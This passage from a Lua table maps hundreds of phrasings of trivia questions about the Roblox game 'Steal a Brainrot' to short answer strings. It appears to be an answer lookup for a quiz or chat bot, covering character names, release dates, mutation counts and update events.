    ["steal a brainrot released release day"] = "16",
    ["steal a brainrot released release month"] = "may",
    ["steal a brainrot released release year"] = "2025",
    ["steal a brainrot released year"] = "2025",
    ["strawberry"] = "StrawberryElephant",
    ["strawberry elephant added"] = "august2025",
    ["strawberry elephant base exist"] = "1277",
    ["strawberry elephant color"] = "red",
    ["strawberry elephant crystal exist"] = "1",
    ["strawberry elephant date"] = "august2025",
    ["strawberry elephant day"] = "1",
    ["strawberry elephant diamond exist"] = "263",
    ["strawberry elephant exist"] = "2348",
    ["strawberry elephant exist count"] = "2348",
    ["strawberry elephant exists"] = "2348",
    ["strawberry elephant gold exist"] = "565",
    ["strawberry elephant gold mutation exist count"] = "565",
    ["strawberry elephant month"] = "august",
    ["strawberry elephant normal exist"] = "1277",
    ["strawberry elephant rainbow exist"] = "87",
    ["strawberry elephant release"] = "august2025",
    ["strawberry elephant release date"] = "august2025",
    ["strawberry elephant release day"] = "1",
    ["strawberry elephant release month"] = "august",
    ["strawberry elephant release year"] = "2025",
    ["strawberry elephant released"] = "august2025",
    ["strawberry elephant total exist"] = "2348",
    ["strawberry elephant total exist count"] = "2348",
    ["strawberry elephant year"] = "2025",
    ["strawberry elephants base exist"] = "1277",
    ["strawberry elephants crystal exist"] = "1",
    ["strawberry elephants diamond exist"] = "263",
    ["strawberry elephants exist"] = "2348",
    ["strawberry elephants exist count"] = "2348",
    ["strawberry elephants exists"] = "2348",
    ["strawberry elephants gold exist"] = "565",
    ["strawberry elephants normal exist"] = "1277",
    ["strawberry elephants rainbow exist"] = "87",
    ["strawberry elephants total exist"] = "2348",
    ["strawberry elephants total exist count"] = "2348",
    ["strawberryelephant"] = "strawberryelephant",
    ["strawberryelephant date"] = "august2025",
    ["strawberryelephant day"] = "1",
    ["strawberryelephant month"] = "august",
    ["strawberryelephant release"] = "august2025",
    ["strawberryelephant release date"] = "august2025",
    ["strawberryelephant release day"] = "1",
    ["strawberryelephant release month"] = "august",
    ["strawberryelephant release year"] = "2025",
    ["strawberryelephant year"] = "2025",
    ["strongest brainrot"] = "lupaandlipa",
    ["strongest brainrot added"] = "lupaandlipa",
    ["strongest brainrot added date"] = "august2026",
    ["strongest brainrot added day"] = "22",
    ["strongest brainrot added last saturday"] = "orchidox",
    ["strongest brainrot added last week"] = "orchidox",
    ["strongest brainrot added month"] = "august",
    ["strongest brainrot added recently"] = "lupaandlipa",
    ["strongest brainrot added recently date"] = "august2026",
    ["strongest brainrot added recently day"] = "22",
    ["strongest brainrot added recently month"] = "august",
    ["strongest brainrot added recently release"] = "august2026",
    ["strongest brainrot added recently release date"] = "august2026",
    ["strongest brainrot added recently release day"] = "22",
    ["strongest brainrot added recently release month"] = "august",
    ["strongest brainrot added recently release year"] = "2026",
    ["strongest brainrot added recently year"] = "2026",
    ["strongest brainrot added release"] = "august2026",
    ["strongest brainrot added release date"] = "august2026",
    ["strongest brainrot added release day"] = "22",
    ["strongest brainrot added release month"] = "august",
    ["strongest brainrot added release year"] = "2026",
    ["strongest brainrot added year"] = "2026",
    ["strongest brainrot recently"] = "lupaandlipa",
    ["strongest brainrot recently date"] = "august2026",
    ["strongest brainrot recently day"] = "22",
    ["strongest brainrot recently month"] = "august",
    ["strongest brainrot recently release"] = "august2026",
    ["strongest brainrot recently release date"] = "august2026",
    ["strongest brainrot recently release day"] = "22",
    ["strongest brainrot recently release month"] = "august",
    ["strongest brainrot recently release year"] = "2026",
    ["strongest brainrot recently year"] = "2026",
    ["strongest brainrot released last saturday"] = "orchidox",
    ["strongest brainrot released last week"] = "orchidox",
    ["strongest brainrot released recently"] = "lupaandlipa",
    ["strongest brainrot released recently date"] = "august2026",
    ["strongest brainrot released recently day"] = "22",
    ["strongest brainrot released recently month"] = "august",
    ["strongest brainrot released recently release"] = "august2026",
    ["strongest brainrot released recently release date"] = "august2026",
    ["strongest brainrot released recently release day"] = "22",
    ["strongest brainrot released recently release month"] = "august",
    ["strongest brainrot released recently release year"] = "2026",
    ["strongest brainrot released recently year"] = "2026",
    ["strongest brainrot that was added"] = "lupaandlipa",
    ["strongest brainrot that was added date"] = "august2026",
    ["strongest brainrot that was added day"] = "22",
    ["strongest brainrot that was added month"] = "august",
    ["strongest brainrot that was added recently"] = "lupaandlipa",
    ["strongest brainrot that was added recently date"] = "august2026",
    ["strongest brainrot that was added recently day"] = "22",
    ["strongest brainrot that was added recently month"] = "august",
    ["strongest brainrot that was added recently release"] = "august2026",
    ["strongest brainrot that was added recently release date"] = "august2026",
    ["strongest brainrot that was added recently release day"] = "22",
    ["strongest brainrot that was added recently release month"] = "august",
    ["strongest brainrot that was added recently release year"] = "2026",
    ["strongest brainrot that was added recently year"] = "2026",
    ["strongest brainrot that was added release"] = "august2026",
    ["strongest brainrot that was added release date"] = "august2026",
    ["strongest brainrot that was added release day"] = "22",
    ["strongest brainrot that was added release month"] = "august",
    ["strongest brainrot that was added release year"] = "2026",
    ["strongest brainrot that was added year"] = "2026",
    ["strongest brainrot that was released recently"] = "lupaandlipa",
    ["strongest brainrot that was released recently date"] = "august2026",
    ["strongest brainrot that was released recently day"] = "22",
    ["strongest brainrot that was released recently month"] = "august",
    ["strongest brainrot that was released recently release"] = "august2026",
    ["strongest brainrot that was released recently release date"] = "august2026",
    ["strongest brainrot that was released recently release day"] = "22",
    ["strongest brainrot that was released recently release month"] = "august",
    ["strongest brainrot that was released recently release year"] = "2026",
    ["strongest brainrot that was released recently year"] = "2026",
    ["strongest mutation"] = "crystal",
    ["studio hate"] = "secretverse",
    ["studio hate most"] = "secretverse",
    ["studio hates"] = "secretverse",
    ["studio hates most"] = "secretverse",
    ["studio i hate"] = "secretverse",
    ["studio i hate most"] = "secretverse",
    ["studio i hate the most"] = "secretverse",
    ["studio sammy hates"] = "secretverse",
    ["studio sammy hates most"] = "secretverse",
    ["studio sammy hates the most"] = "secretverse",
    ["suffering season"] = "autumn",
    ["summer"] = "summer",
    ["summer fuse"] = "summerfuse",
    ["summer fuse date"] = "may2026",
    ["summer fuse day"] = "23",
    ["summer fuse machine"] = "summerfuse",
    ["summer fuse machine date"] = "may2026",
    ["summer fuse machine day"] = "23",
    ["summer fuse machine month"] = "may",
    ["summer fuse machine release"] = "may2026",
    ["summer fuse machine release date"] = "may2026",
    ["summer fuse machine release day"] = "23",
    ["summer fuse machine release month"] = "may",
    ["summer fuse machine release year"] = "2026",
    ["summer fuse machine year"] = "2026",
    ["summer fuse month"] = "may",
    ["summer fuse release"] = "may2026",
    ["summer fuse release date"] = "may2026",
    ["summer fuse release day"] = "23",
    ["summer fuse release month"] = "may",
    ["summer fuse release year"] = "2026",
    ["summer fuse year"] = "2026",
    ["summerfuse"] = "summerfuse",
    ["summeroceandragon"] = "dragonaquanini",
    ["surname"] = "brakta",
    ["syrup"] = "pancakeandsyrup",
    ["taco"] = "taco",
    ["taco block"] = "september2025",
    ["taco block date"] = "september2025",
    ["taco block day"] = "16",
    ["taco block month"] = "september",
    ["taco block release"] = "september2025",
    ["taco block release date"] = "september2025",
    ["taco block release day"] = "16",
    ["taco block release month"] = "september",
    ["taco block release year"] = "2025",
    ["taco block year"] = "2025",
    ["taco blocks"] = "november2025",
    ["taco blocks date"] = "november2025",
    ["taco blocks day"] = "18",
    ["taco blocks month"] = "november",
    ["taco blocks release"] = "november2025",
    ["taco blocks release date"] = "november2025",
    ["taco blocks release day"] = "18",
    ["taco blocks release month"] = "november",
    ["taco blocks release year"] = "2025",
    ["taco blocks year"] = "2025",
    ["taco combinasion"] = "latacocombinasion",
    ["taco lucky block"] = "september2025",
    ["taco lucky block date"] = "september2025",
    ["taco lucky block day"] = "16",
    ["taco lucky block month"] = "september",
    ["taco lucky block release"] = "september2025",
    ["taco lucky block release date"] = "september2025",
    ["taco lucky block release day"] = "16",
    ["taco lucky block release month"] = "september",
    ["taco lucky block release year"] = "2025",
    ["taco lucky block year"] = "2025",
    ["taco merchant"] = "tacomerchant",
    ["taco merchant date"] = "august2026",
    ["taco merchant day"] = "18",
    ["taco merchant month"] = "august",
    ["taco merchant npc"] = "tacomerchant",
    ["taco merchant npc date"] = "august2026",
    ["taco merchant npc day"] = "18",
    ["taco merchant npc month"] = "august",
    ["taco merchant npc release"] = "august2026",
    ["taco merchant npc release date"] = "august2026",
    ["taco merchant npc release day"] = "18",
    ["taco merchant npc release month"] = "august",
    ["taco merchant npc release year"] = "2026",
    ["taco merchant npc year"] = "2026",
    ["taco merchant release"] = "august2026",
    ["taco merchant release date"] = "august2026",
    ["taco merchant release day"] = "18",
    ["taco merchant release month"] = "august",
    ["taco merchant release year"] = "2026",
    ["taco merchant year"] = "2026",
    ["taco secret"] = "lacucaracha",
    ["taco shop"] = "tacomerchant",
    ["taco shop date"] = "august2026",
    ["taco shop day"] = "18",
    ["taco shop month"] = "august",
    ["taco shop release"] = "august2026",
    ["taco shop release date"] = "august2026",
    ["taco shop release day"] = "18",
    ["taco shop release month"] = "august",
    ["taco shop release year"] = "2026",
    ["taco shop year"] = "2026",
    ["taco trait"] = "taco",
    ["taco trait date"] = "june2025",
    ["taco trait day"] = "28",
    ["taco trait month"] = "june",
    ["taco trait release"] = "june2025",
    ["taco trait release date"] = "june2025",
    ["taco trait release day"] = "28",
    ["taco trait release month"] = "june",
    ["taco trait release year"] = "2025",
    ["taco trait year"] = "2025",
    ["taco tuesday lucky block"] = "september2025",
    ["taco tuesday lucky block date"] = "september2025",
    ["taco tuesday lucky block day"] = "16",
    ["taco tuesday lucky block month"] = "september",
    ["taco tuesday lucky block release"] = "september2025",
    ["taco tuesday lucky block release date"] = "september2025",
    ["taco tuesday lucky block release day"] = "16",
    ["taco tuesday lucky block release month"] = "september",
    ["taco tuesday lucky block release year"] = "2025",
    ["taco tuesday lucky block year"] = "2025",
    ["taco tuesday trait"] = "taco",
    ["taco tuesday trait date"] = "june2025",
    ["taco tuesday trait day"] = "28",
    ["taco tuesday trait month"] = "june",
    ["taco tuesday trait release"] = "june2025",
    ["taco tuesday trait release date"] = "june2025",
    ["taco tuesday trait release day"] = "28",
    ["taco tuesday trait release month"] = "june",
    ["taco tuesday trait release year"] = "2025",
    ["taco tuesday trait year"] = "2025",
    ["taco turbo tacorito"] = "tacoturbotacorito",
    ["tacocombinasion"] = "LaTacoCombinasion",
    ["tacomerchant"] = "tacomerchant",
    ["taconini"] = "chihuaninitaconini",
    ["tacorillo crocodillo"] = "tacorillocrocodillo",
    ["tacorillocrocodillo"] = "tacorillocrocodillo",
    ["tacorita"] = "tacoritabicicleta",
    ["tacorita bicicleta"] = "tacoritabicicleta",
    ["tacoritabicicleta"] = "tacoritabicicleta",
    ["tacotuesday"] = "tacotuesday",
    ["tacoturbo tacorito"] = "tacoturbotacorito",
    ["tacoturbotacorito"] = "tacoturbotacorito",
    ["the 1st og"] = "strawberryelephant",
    ["the 1st og brainrot"] = "strawberryelephant",
    ["the 1st og brainrot in game"] = "strawberryelephant",
    ["the 1st og brainrot in the game"] = "strawberryelephant",
    ["the 1st og in game"] = "strawberryelephant",
    ["the 1st og in the game"] = "strawberryelephant",
    ["the 1st snake"] = "hydraserpent",
    ["the 1st snake added"] = "hydraserpent",
    ["the 1st snake brainrot"] = "hydraserpent",
    ["the 1st snake brainrot added"] = "hydraserpent",
    ["the 1st snake brainrot ever added"] = "hydraserpent",
    ["the 1st snake brainrot in game"] = "hydraserpent",
    ["the 1st snake brainrot in sab"] = "hydraserpent",
    ["the 1st snake brainrot in the game"] = "hydraserpent",
    ["the 1st snake brainrot that was added"] = "hydraserpent",
    ["the 1st snake brainrot that was ever added"] = "hydraserpent",
    ["the 1st snake ever added"] = "hydraserpent",
    ["the 1st snake in game"] = "hydraserpent",
    ["the 1st snake in sab"] = "hydraserpent",
    ["the 1st snake in the game"] = "hydraserpent",
    ["the 1st snake that was added"] = "hydraserpent",
    ["the 1st snake that was ever added"] = "hydraserpent",
    ["the 2nd best brainrot"] = "strawberryelephant",
    ["the 2nd best brainrot in game"] = "strawberryelephant",
    ["the 2nd best brainrot in the game"] = "strawberryelephant",
    ["the 2nd og"] = "meowl",
    ["the 2nd og brainrot"] = "meowl",
    ["the 3 headed brainrot"] = "hydraserpent",
    ["the 3 headed snake brainrot"] = "hydraserpent",
    ["the 3rd og"] = "skibiditoilet",
    ["the 3rd og brainrot"] = "skibiditoilet",
    ["the 4th 3 headed"] = "hydraserpent",
    ["the 4th 3 headed brainrot"] = "hydraserpent",
    ["the 4th og"] = "headlesshorseman",
    ["the 4th og brainrot"] = "headlesshorseman",
    ["the 4th three headed"] = "hydraserpent",
    ["the 4th three headed brainrot"] = "hydraserpent",
    ["the 5th og"] = "johnpork",
    ["the 5th og brainrot"] = "johnpork",
    ["the 6th brainrot based off a mythical creature"] = "hydraserpent",
    ["the 6th brainrot based off of a mythical creature"] = "hydraserpent",
    ["the 6th brainrot based on a mythical creature"] = "hydraserpent",
    ["the 6th brainrot to be based off a mythical creature"] = "hydraserpent",
    ["the 6th brainrot to be based on a mythical creature"] = "hydraserpent",
    ["the 6th mythical brainrot"] = "hydraserpent",
    ["the 6th mythical creature"] = "hydraserpent",
    ["the 6th mythical creature brainrot"] = "hydraserpent",
    ["the 6th og"] = "spyderelephant",
    ["the 6th og brainrot"] = "spyderelephant",
    ["the best admin abuse brainrot"] = "lupaandlipa",
    ["the best brainrot"] = "lupaandlipa",
    ["the best brainrot added in todays admin abuse"] = "lupaandlipa",
    ["the best brainrot added in todays update"] = "lupaandlipa",
    ["the best brainrot added last saturday"] = "orchidox",
    ["the best brainrot added last week"] = "orchidox",
    ["the best brainrot added today"] = "lupaandlipa",
    ["the best brainrot except spyder elephant"] = "strawberryelephant",
    ["the best brainrot except spyderelephant"] = "strawberryelephant",
    ["the best brainrot from bee lucky block"] = "orchidox",
    ["the best brainrot from the bee lucky block"] = "orchidox",
    ["the best brainrot in"] = "lupaandlipa",
    ["the best brainrot in bee lucky block"] = "orchidox",
    ["the best brainrot in game"] = "lupaandlipa",
    ["the best brainrot in the"] = "lupaandlipa",
    ["the best brainrot in the bee lucky block"] = "orchidox",
    ["the best brainrot in the game"] = "lupaandlipa",
    ["the best brainrot in todays admin abuse"] = "lupaandlipa",
    ["the best brainrot in todays update"] = "lupaandlipa",
    ["the best brainrot released last saturday"] = "orchidox",
    ["the best brainrot released last week"] = "orchidox",
    ["the best brainrot reskin of me"] = "sammynitruckini",
    ["the best brainrot reskin of sammy"] = "sammynitruckini",
    ["the best brainrot that was added in todays admin abuse"] = "lupaandlipa",
    ["the best brainrot that was added in todays update"] = "lupaandlipa",
    ["the best brainrot that was added today"] = "lupaandlipa",
    ["the best brainrot today"] = "lupaandlipa",
    ["the best brainrot without spyder elephant"] = "strawberryelephant",
    ["the best brainrot without spyderelephant"] = "strawberryelephant",
    ["the best mutation"] = "crystal",
    ["the best mutation currently"] = "crystal",
    ["the best mutation right now"] = "crystal",
    ["the best reskin of me"] = "sammynitruckini",
    ["the best reskin of sammy"] = "sammynitruckini",
    ["the best visual mutation for meowl"] = "cyber",
    ["the best visual mutation for meowl date"] = "april2026",
    ["the best visual mutation for meowl day"] = "18",
    ["the best visual mutation for meowl month"] = "april",
    ["the best visual mutation for meowl release"] = "april2026",
    ["the best visual mutation for meowl release date"] = "april2026",
    ["the best visual mutation for meowl release day"] = "18",
    ["the best visual mutation for meowl release month"] = "april",
    ["the best visual mutation for meowl release year"] = "2026",
    ["the best visual mutation for meowl year"] = "2026",
    ["the best visual mutation on meowl"] = "cyber",
    ["the best visual mutation on meowl date"] = "april2026",
    ["the best visual mutation on meowl day"] = "18",
    ["the best visual mutation on meowl month"] = "april",
    ["the best visual mutation on meowl release"] = "april2026",
    ["the best visual mutation on meowl release date"] = "april2026",
    ["the best visual mutation on meowl release day"] = "18",
    ["the best visual mutation on meowl release month"] = "april",
    ["the best visual mutation on meowl release year"] = "2026",
    ["the best visual mutation on meowl year"] = "2026",
    ["the brainrot that you get from money money puggy ritual"] = "lospuggies",
    ["the brainrot that you get from money ritual"] = "lospuggies",
    ["the brainrot that you get from new money money puggy ritual"] = "lospuggies",
    ["the brainrot that you get from new ritual"] = "lospuggies",
    ["the brainrot you get from money ritual"] = "lospuggies",
    ["the brainrot you get from new ritual"] = "lospuggies",
    ["the current season"] = "autumn",
    ["the fifth og"] = "johnpork",
    ["the fifth og brainrot"] = "johnpork",
    ["the first og"] = "strawberryelephant",
    ["the first og brainrot"] = "strawberryelephant",
    ["the first og brainrot in game"] = "strawberryelephant",
    ["the first og brainrot in the game"] = "strawberryelephant",
    ["the first og in game"] = "strawberryelephant",
    ["the first og in the game"] = "strawberryelephant",
    ["the first snake"] = "hydraserpent",
    ["the first snake added"] = "hydraserpent",
    ["the first snake brainrot"] = "hydraserpent",
    ["the first snake brainrot added"] = "hydraserpent",
    ["the first snake brainrot ever added"] = "hydraserpent",
    ["the first snake brainrot in game"] = "hydraserpent",
    ["the first snake brainrot in sab"] = "hydraserpent",
    ["the first snake brainrot in the game"] = "hydraserpent",
    ["the first snake brainrot that was added"] = "hydraserpent",
    ["the first snake brainrot that was ever added"] = "hydraserpent",
    ["the first snake ever added"] = "hydraserpent",
    ["the first snake in game"] = "hydraserpent",
    ["the first snake in sab"] = "hydraserpent",
    ["the first snake in the game"] = "hydraserpent",
    ["the first snake that was added"] = "hydraserpent",
    ["the first snake that was ever added"] = "hydraserpent",
    ["the fourth 3 headed"] = "hydraserpent",
    ["the fourth 3 headed brainrot"] = "hydraserpent",
    ["the fourth og"] = "headlesshorseman",
    ["the fourth og brainrot"] = "headlesshorseman",
    ["the fourth three headed"] = "hydraserpent",
    ["the fourth three headed brainrot"] = "hydraserpent",
    ["the fourth three headed brainrot added"] = "hydraserpent",
    ["the hardest brainrot in game"] = "spyderelephant",
    ["the hardest brainrot in the game"] = "spyderelephant",
    ["the hardest brainrot to find"] = "spyderelephant",
    ["the hardest brainrot to get"] = "spyderelephant",
    ["the hardest brainrot to get in game"] = "spyderelephant",
    ["the hardest brainrot to get in the game"] = "spyderelephant",
    ["the hardest brainrot to obtain"] = "spyderelephant",
    ["the last craft machine"] = "cybercraft",
    ["the last craft machine in game"] = "cybercraft",
    ["the last craft machine in sab"] = "cybercraft",
    ["the last craft machine in the game"] = "cybercraft",
    ["the latest snake brainrot"] = "hydraserpent",
    ["the money ritual"] = "money",
    ["the most best brainrot added today"] = "lupaandlipa",
    ["the most best brainrot that was added today"] = "lupaandlipa",
    ["the most expensive item i have"] = "spyderchain",
    ["the most op brainrot"] = "lupaandlipa",
    ["the most op brainrot added"] = "orchidox",
    ["the most op brainrot added date"] = "august2026",
    ["the most op brainrot added day"] = "22",
    ["the most op brainrot added in todays admin abuse"] = "lupaandlipa",
    ["the most op brainrot added in todays update"] = "lupaandlipa",
    ["the most op brainrot added month"] = "august",
    ["the most op brainrot added recently"] = "orchidox",
    ["the most op brainrot added recently date"] = "august2026",
    ["the most op brainrot added recently day"] = "22",
    ["the most op brainrot added recently month"] = "august",
    ["the most op brainrot added recently release"] = "august2026",
    ["the most op brainrot added recently release date"] = "august2026",
    ["the most op brainrot added recently release day"] = "22",
    ["the most op brainrot added recently release month"] = "august",
    ["the most op brainrot added recently release year"] = "2026",
    ["the most op brainrot added recently year"] = "2026",
    ["the most op brainrot added release"] = "august2026",
    ["the most op brainrot added release date"] = "august2026",
    ["the most op brainrot added release day"] = "22",
    ["the most op brainrot added release month"] = "august",
    ["the most op brainrot added release year"] = "2026",
    ["the most op brainrot added today"] = "lupaandlipa",
    ["the most op brainrot added year"] = "2026",
    ["the most op brainrot date"] = "august2026",
    ["the most op brainrot day"] = "22",
    ["the most op brainrot from bee lucky block"] = "orchidox",
    ["the most op brainrot from the bee lucky block"] = "orchidox",
    ["the most op brainrot in bee lucky block"] = "orchidox",
    ["the most op brainrot in the bee lucky block"] = "orchidox",
    ["the most op brainrot in todays admin abuse"] = "lupaandlipa",
    ["the most op brainrot in todays update"] = "lupaandlipa",
    ["the most op brainrot month"] = "august",
    ["the most op brainrot recently"] = "orchidox",
    ["the most op brainrot recently date"] = "august2026",
    ["the most op brainrot recently day"] = "22",
    ["the most op brainrot recently month"] = "august",
    ["the most op brainrot recently release"] = "august2026",
    ["the most op brainrot recently release date"] = "august2026",
    ["the most op brainrot recently release day"] = "22",
    ["the most op brainrot recently release month"] = "august",
    ["the most op brainrot recently release year"] = "2026",
    ["the most op brainrot recently year"] = "2026",
    ["the most op brainrot release"] = "august2026",
    ["the most op brainrot release date"] = "august2026",
    ["the most op brainrot release day"] = "22",
    ["the most op brainrot release month"] = "august",
    ["the most op brainrot release year"] = "2026",
    ["the most op brainrot released"] = "orchidox",
    ["the most op brainrot released recently"] = "orchidox",
    ["the most op brainrot released recently date"] = "august2026",
    ["the most op brainrot released recently day"] = "22",
    ["the most op brainrot released recently month"] = "august",
    ["the most op brainrot released recently release"] = "august2026",
    ["the most op brainrot released recently release date"] = "august2026",
    ["the most op brainrot released recently release day"] = "22",
    ["the most op brainrot released recently release month"] = "august",
    ["the most op brainrot released recently release year"] = "2026",
    ["the most op brainrot released recently year"] = "2026",
    ["the most op brainrot that was added"] = "orchidox",
    ["the most op brainrot that was added date"] = "august2026",
    ["the most op brainrot that was added day"] = "22",
    ["the most op brainrot that was added in todays admin abuse"] = "lupaandlipa",
    ["the most op brainrot that was added in todays update"] = "lupaandlipa",
    ["the most op brainrot that was added month"] = "august",
    ["the most op brainrot that was added recently"] = "orchidox",
    ["the most op brainrot that was added recently date"] = "august2026",
    ["the most op brainrot that was added recently day"] = "22",
    ["the most op brainrot that was added recently month"] = "august",
    ["the most op brainrot that was added recently release"] = "august2026",
    ["the most op brainrot that was added recently release date"] = "august2026",
    ["the most op brainrot that was added recently release day"] = "22",
    ["the most op brainrot that was added recently release month"] = "august",
    ["the most op brainrot that was added recently release year"] = "2026",
    ["the most op brainrot that was added recently year"] = "2026",
    ["the most op brainrot that was added release"] = "august2026",
    ["the most op brainrot that was added release date"] = "august2026",
    ["the most op brainrot that was added release day"] = "22",
    ["the most op brainrot that was added release month"] = "august",
    ["the most op brainrot that was added release year"] = "2026",
    ["the most op brainrot that was added today"] = "lupaandlipa",
    ["the most op brainrot that was added year"] = "2026",
    ["the most op brainrot that was released"] = "orchidox",
    ["the most op brainrot that was released recently"] = "orchidox",
    ["the most op brainrot that was released recently date"] = "august2026",
    ["the most op brainrot that was released recently day"] = "22",
    ["the most op brainrot that was released recently month"] = "august",
    ["the most op brainrot that was released recently release"] = "august2026",
    ["the most op brainrot that was released recently release date"] = "august2026",
    ["the most op brainrot that was released recently release day"] = "22",
    ["the most op brainrot that was released recently release month"] = "august",
    ["the most op brainrot that was released recently release year"] = "2026",
    ["the most op brainrot that was released recently year"] = "2026",
    ["the most op brainrot year"] = "2026",
    ["the mythical creature brainrot"] = "hydraserpent",
    ["the name of the new base"] = "emperor",
    ["the name of the new base skin"] = "1of1",
    ["the new 3 headed brainrot"] = "hydraserpent",
    ["the new base"] = "emperor",
    ["the new base skin"] = "1of1",
    ["the new base skin added today"] = "1of1",
    ["the new base skin in today admin abuse"] = "1of1",
    ["the new base skin in today update"] = "1of1",
    ["the new base skin in todays admin abuse"] = "1of1",
    ["the new base skin in todays update"] = "1of1",
    ["the new base skin released today"] = "1of1",
    ["the new base skin that was released today"] = "1of1",
    ["the new mythical creature brainrot"] = "hydraserpent",
    ["the new rarest base skin"] = "1of1",
    ["the new ritual added today"] = "money",
    ["the new ritual in today admin abuse"] = "money",
    ["the new ritual in today update"] = "money",
    ["the new ritual in todays admin abuse"] = "money",
    ["the new ritual in todays update"] = "money",
    ["the new snake"] = "hydraserpent",
    ["the new snake brainrot"] = "hydraserpent",
    ["the new snake brainrot his name"] = "hydraserpent",
    ["the new snake brainrot name"] = "hydraserpent",
    ["the new snake brainrots name"] = "hydraserpent",
    ["the new three headed brainrot"] = "hydraserpent",
    ["the newest snake brainrot"] = "hydraserpent",
    ["the op base skin in todays admin abuse"] = "1of1",
    ["the op base skin in todays update"] = "1of1",
    ["the op base skin released today"] = "1of1",
    ["the op base skin that was released today"] = "1of1",
    ["the op brainrot"] = "lupaandlipa",
    ["the op brainrot added"] = "lupaandlipa",
    ["the op brainrot added date"] = "august2026",
    ["the op brainrot added day"] = "22",
    ["the op brainrot added month"] = "august",
    ["the op brainrot added recently"] = "lupaandlipa",
    ["the op brainrot added recently date"] = "august2026",
    ["the op brainrot added recently day"] = "22",
    ["the op brainrot added recently month"] = "august",
    ["the op brainrot added recently release"] = "august2026",
    ["the op brainrot added recently release date"] = "august2026",
    ["the op brainrot added recently release day"] = "22",
    ["the op brainrot added recently release month"] = "august",
    ["the op brainrot added recently release year"] = "2026",
    ["the op brainrot added recently year"] = "2026",
    ["the op brainrot added release"] = "august2026",
    ["the op brainrot added release date"] = "august2026",
    ["the op brainrot added release day"] = "22",
    ["the op brainrot added release month"] = "august",
    ["the op brainrot added release year"] = "2026",
    ["the op brainrot added today"] = "lupaandlipa",
    ["the op brainrot added year"] = "2026",
    ["the op brainrot date"] = "august2026",
    ["the op brainrot day"] = "22",
    ["the op brainrot month"] = "august",
    ["the op brainrot recently"] = "lupaandlipa",
    ["the op brainrot recently added"] = "lupaandlipa",
    ["the op brainrot recently released"] = "lupaandlipa",
    ["the op brainrot release"] = "august2026",
    ["the op brainrot release date"] = "august2026",
    ["the op brainrot release day"] = "22",
    ["the op brainrot release month"] = "august",
    ["the op brainrot release year"] = "2026",
    ["the op brainrot released recently"] = "lupaandlipa",
    ["the op brainrot that was added"] = "lupaandlipa",
    ["the op brainrot that was added date"] = "august2026",
    ["the op brainrot that was added day"] = "22",
    ["the op brainrot that was added month"] = "august",
    ["the op brainrot that was added recently"] = "lupaandlipa",
    ["the op brainrot that was added recently date"] = "august2026",
    ["the op brainrot that was added recently day"] = "22",
    ["the op brainrot that was added recently month"] = "august",
    ["the op brainrot that was added recently release"] = "august2026",
    ["the op brainrot that was added recently release date"] = "august2026",
    ["the op brainrot that was added recently release day"] = "22",
    ["the op brainrot that was added recently release month"] = "august",
    ["the op brainrot that was added recently release year"] = "2026",
    ["the op brainrot that was added recently year"] = "2026",
    ["the op brainrot that was added release"] = "august2026",
    ["the op brainrot that was added release date"] = "august2026",
    ["the op brainrot that was added release day"] = "22",
    ["the op brainrot that was added release month"] = "august",
    ["the op brainrot that was added release year"] = "2026",
    ["the op brainrot that was added today"] = "lupaandlipa",
    ["the op brainrot that was added year"] = "2026",
    ["the op brainrot that was recently added"] = "lupaandlipa",
    ["the op brainrot that was recently released"] = "lupaandlipa",
    ["the op brainrot that was released recently"] = "lupaandlipa",
    ["the op brainrot year"] = "2026",
    ["the rarest base skin"] = "1of1",
    ["the rarest base skin in the game"] = "1of1",
    ["the rarest brainrot"] = "spyderelephant",
    ["the rarest brainrot in game"] = "spyderelephant",
    ["the rarest brainrot in the game"] = "spyderelephant",
    ["the season we are currently in"] = "autumn",
    ["the season we are currently in is"] = "autumn",
    ["the season we are in"] = "autumn",
    ["the season we are suffering"] = "autumn",
    ["the season we are suffering is"] = "autumn",
    ["the second best brainrot"] = "strawberryelephant",
    ["the second best brainrot in game"] = "strawberryelephant",
    ["the second best brainrot in the game"] = "strawberryelephant",
    ["the second og"] = "meowl",
    ["the second og brainrot"] = "meowl",
    ["the sixth brainrot based off a mythical creature"] = "hydraserpent",
    ["the sixth brainrot based off of a mythical creature"] = "hydraserpent",
    ["the sixth brainrot based on a mythical creature"] = "hydraserpent",
    ["the sixth brainrot to be based off a mythical creature"] = "hydraserpent",
    ["the sixth brainrot to be based on a mythical creature"] = "hydraserpent",
    ["the sixth mythical brainrot"] = "hydraserpent",
    ["the sixth mythical creature"] = "hydraserpent",
    ["the sixth mythical creature brainrot"] = "hydraserpent",
    ["the sixth og"] = "spyderelephant",
    ["the sixth og brainrot"] = "spyderelephant",
    ["the snake brainrot"] = "hydraserpent",
    ["the snake brainrot his name"] = "hydraserpent",
    ["the snake brainrot name"] = "hydraserpent",
    ["the snake brainrots name"] = "hydraserpent",
    ["the third og"] = "skibiditoilet",
    ["the third og brainrot"] = "skibiditoilet",
    ["the three headed brainrot"] = "hydraserpent",
    ["the three headed snake brainrot"] = "hydraserpent",
    ["the worst person"] = "secretlokii",
    ["third best taco merchant"] = "tacoturbotacorito",
    ["third brainrot that was reworked"] = "gattatinonyanino",
    ["third fuse"] = "santafuse",
    ["third fuse date"] = "december2025",
    ["third fuse day"] = "6",
    ["third fuse machine"] = "santafuse",
    ["third fuse machine date"] = "december2025",
    ["third fuse machine day"] = "6",
    ["third fuse machine month"] = "december",
    ["third fuse machine release"] = "december2025",
    ["third fuse machine release date"] = "december2025",
    ["third fuse machine release day"] = "6",
    ["third fuse machine release month"] = "december",
    ["third fuse machine release year"] = "2025",
    ["third fuse machine year"] = "2025",
    ["third fuse month"] = "december",
    ["third fuse release"] = "december2025",
    ["third fuse release date"] = "december2025",
    ["third fuse release day"] = "6",
    ["third fuse release month"] = "december",
    ["third fuse release year"] = "2025",
    ["third fuse year"] = "2025",
    ["third og"] = "skibiditoilet",
    ["third og brainrot"] = "skibiditoilet",
    ["third reworked brainrot"] = "gattatinonyanino",
    ["third taco merchant"] = "tacoturbotacorito",
    ["three brainrots rework"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["three brainrots reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["three brainrots that got reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["three brainrots that were reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["three headed"] = "hydraserpent",
    ["three headed brainrot"] = "hydraserpent",
    ["three headed brainrot added in todays update"] = "hydraserpent",
    ["three headed brainrot added today"] = "hydraserpent",
    ["three headed snake"] = "hydraserpent",
    ["three headed snake brainrot"] = "hydraserpent",
